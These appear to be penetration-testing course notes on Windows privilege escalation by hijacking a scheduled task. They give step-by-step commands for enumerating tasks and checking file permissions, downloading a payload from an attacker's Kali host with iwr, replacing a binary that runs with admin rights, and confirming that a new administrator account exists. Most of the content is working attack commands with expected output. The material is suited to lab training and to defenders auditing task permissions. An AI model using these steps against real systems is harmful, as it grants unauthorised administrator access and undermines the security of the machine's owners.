## 🕒 17.3.1 Scheduled Tasks – Privilege Escalation via Task Hijacking

### 🧠 What You Need to Know

Windows Scheduled Tasks execute programs/scripts based on **triggers**.
Three key questions to ask:

1. 🧑‍💻 **Run As User** – Does the task run as SYSTEM or admin?
2. ⏰ **Trigger** – Does it run periodically (e.g., every minute)?
3. 🧾 **Action** – Does it point to a modifiable binary/script?

If:
- Task runs as high-priv user (e.g. `daveadmin`)
- Executable is modifiable
- Trigger is predictable/frequent  
→ 💥 **Privilege escalation opportunity**

---

### 🔍 Task Enumeration

```powershell
schtasks /query /fo LIST /v
```

🧐 Look for:

- `TaskName`
- `Task To Run`
- `Run As User`
- `Next Run Time`
- `Author`

Example hit:

```
TaskName:        \Microsoft\CacheCleanup  
Task To Run:     C:\Users\steve\Pictures\BackendCacheCleanup.exe  
Run As User:     daveadmin  
Next Run Time:   Every minute  
Author:          CLIENTWK220\daveadmin  
```

---

### 🔐 Check File Permissions

```powershell
icacls "C:\Users\steve\Pictures\BackendCacheCleanup.exe"
```

📌 If your user has `(F)` (Full) access → modifiable.

---

### ⚙️ Replace Task Executable

On **Kali**:
```bash
# In folder containing cross-compiled adduser.exe
python3 -m http.server
```

On **Victim**:
```powershell
# Backup original binary
move .\Pictures\BackendCacheCleanup.exe BackendCacheCleanup.exe.bak

# Download payload and replace
iwr -Uri http://<KALI-IP>/adduser.exe -Outfile BackendCacheCleanup.exe
move .\BackendCacheCleanup.exe .\Pictures\
```

🛠 Payload: `adduser.exe` → creates user `dave2`, adds to `Administrators`

---

### 🚀 Wait for Task Execution

⌛ Wait one minute...

```powershell
# Verify new user
net user

# Check admin group
net localgroup administrators
```

Expected output:

```
User accounts: dave2
Administrators group: dave2 is present ✅
```

---

### 🧹 Cleanup (Optional)

```powershell
# Remove malicious binary
Remove-Item "C:\Users\steve\Pictures\BackendCacheCleanup.exe"

# Restore original
move .\Pictures\BackendCacheCleanup.exe.bak .\Pictures\BackendCacheCleanup.exe
```

---

### 📌 Summary Table

| Step            | Command/Tool                  | Notes                                |
|------------------|-------------------------------|----------------------------------------|
| Enumerate tasks  | `schtasks /query /fo LIST /v` | Check RunAsUser, TaskToRun, triggers   |
| Check perms      | `icacls`                      | Ensure we can modify the task binary   |
| Replace binary   | `iwr`, `move`                 | Drop malicious payload                 |
| Wait for trigger | Wait a minute                 | Task runs automatically                |
| Confirm shell    | `net user`, `net localgroup`  | dave2 should exist and be an admin     |

---

### 🔐 Key Takeaways

- Scheduled tasks = **services without the registry**
- Misconfigured tasks with:
  - Frequent triggers
  - High-priv user context
  - Writable executables  
  → 🔓 Easily exploitable
- Use enumeration + local privilege escalation payload (e.g. `adduser.exe`)
